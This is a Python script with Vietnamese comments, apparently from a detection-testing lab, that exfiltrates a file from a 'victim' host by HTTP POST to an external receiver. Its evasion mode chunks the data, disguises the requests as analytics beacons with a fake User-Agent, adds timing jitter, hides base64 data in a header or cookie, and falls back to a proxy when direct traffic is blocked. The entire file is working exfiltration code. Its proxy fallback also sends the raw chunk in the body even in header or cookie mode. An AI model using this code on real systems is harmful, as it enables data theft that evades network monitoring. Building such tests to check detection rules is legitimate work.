#!/usr/bin/env python3
"""Kenh 1 - HTTP POST exfiltration (chay tren Victim).

baseline : gui nguyen file trong MOT request POST toi receiver.
evasion  : chia nho, nhieu POST gia dang analytics beacon, kem jitter.

Vi tri giau du lieu (--via, khop receiver.py):
  body   : trong than request (mac dinh, dung luong lon)
  header : base64 trong header X-Exfil-Data
  cookie : base64 trong cookie exfil=<...>  (kich hoat rule 1000011 "cookie qua lon")
header/cookie dung luong nho (dung doan 2KB) -> chi minh hoa vi tri giau, khong
phai kenh throughput. Voi payload lon nen chay --via body.

Thu ket noi TRUC TIEP toi External; neu bi chan (che do block cua Gateway),
tu dong chuyen sang di qua Squid proxy -> minh hoa "proxy ep buoc + gioi han body".
Chi dung thu vien chuan.
"""
import argparse
import base64
import hashlib
import os
import sys
import urllib.request

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "common"))
from exfil_lib import read_payload, chunks, jitter, new_session, load_env  # noqa: E402


def post(url, data, headers, proxy=None, timeout=5):
    handler = urllib.request.ProxyHandler({"http": proxy} if proxy else {})
    opener = urllib.request.build_opener(handler)
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    with opener.open(req, timeout=timeout) as resp:
        return resp.status, resp.read()


def main():
    env = load_env()
    ap = argparse.ArgumentParser()
    ap.add_argument("variant", choices=["baseline", "evasion"])
    ap.add_argument("--via", choices=["body", "header", "cookie"], default="body",
                    help="vi tri giau du lieu (mac dinh body)")
    ap.add_argument("--host", default=env.get("EXT_IP", "10.10.20.10"))
    ap.add_argument("--port", default=env.get("HTTP_RECEIVER_PORT", "8080"))
    ap.add_argument("--proxy", default=f"http://{env.get('GW_INT_IP','10.10.10.1')}:{env.get('SQUID_PORT','3128')}")
    args = ap.parse_args()

    data = read_payload()
    session = new_session("http")
    full_hash = hashlib.sha256(data).hexdigest()
    url = f"http://{args.host}:{args.port}/upload"
    # Chon kich thuoc doan theo vi tri giau:
    #   body   : baseline = nguyen file; evasion = 16KB (duoi gioi han body 64KB)
    #   header/cookie : 2KB/doan (dung luong header/cookie nho)
    if args.via == "body":
        size = len(data) if args.variant == "baseline" else 16 * 1024
    else:
        size = 2 * 1024
    parts = list(chunks(data, size))

    use_proxy = None  # thu truc tiep truoc
    sent = 0
    for seq, part in enumerate(parts):
        final = "1" if seq == len(parts) - 1 else "0"
        path = "/upload" if args.variant == "baseline" else "/analytics/beacon"
        headers = {
            "Content-Type": "application/octet-stream",
            "X-Exfil-Session": session,
            "X-Exfil-Seq": str(seq),
            "X-Exfil-Final": final,
            "X-Exfil-Sha256": full_hash,
            "User-Agent": "Mozilla/5.0 (analytics)" if args.variant == "evasion" else "curl/8.0",
        }
        # Dat du lieu vao dung vi tri giau. Voi header/cookie: body rong, du lieu base64.
        if args.via == "body":
            payload_bytes = part
        elif args.via == "header":
            headers["X-Exfil-Data"] = base64.b64encode(part).decode()
            payload_bytes = b""
        else:  # cookie
            headers["Cookie"] = "exfil=" + base64.b64encode(part).decode()
            payload_bytes = b""
        target = f"http://{args.host}:{args.port}{path}"
        try:
            status, body = post(target, payload_bytes, headers, proxy=use_proxy)
        except Exception as exc:  # noqa: BLE001
            if use_proxy is None:
                print(f"[http] truc tiep bi chan ({exc}); chuyen sang Squid proxy {args.proxy}")
                use_proxy = args.proxy
                try:
                    status, body = post(target, part, headers, proxy=use_proxy)
                except Exception as exc2:  # noqa: BLE001
                    print(f"[http] qua proxy cung that bai: {exc2}")
                    break
            else:
                print(f"[http] that bai: {exc}")
                break
        sent += len(part)
        print(f"[http] seq={seq} bytes={len(part)} status={status} "
              f"path={'proxy' if use_proxy else 'direct'} resp={body[:80]!r}")
        jitter(args.variant)

    print(f"[http] session={session} variant={args.variant} via={args.via} "
          f"da gui {sent}/{len(data)} bytes; sha256(goc)={full_hash}")


if __name__ == "__main__":
    main()
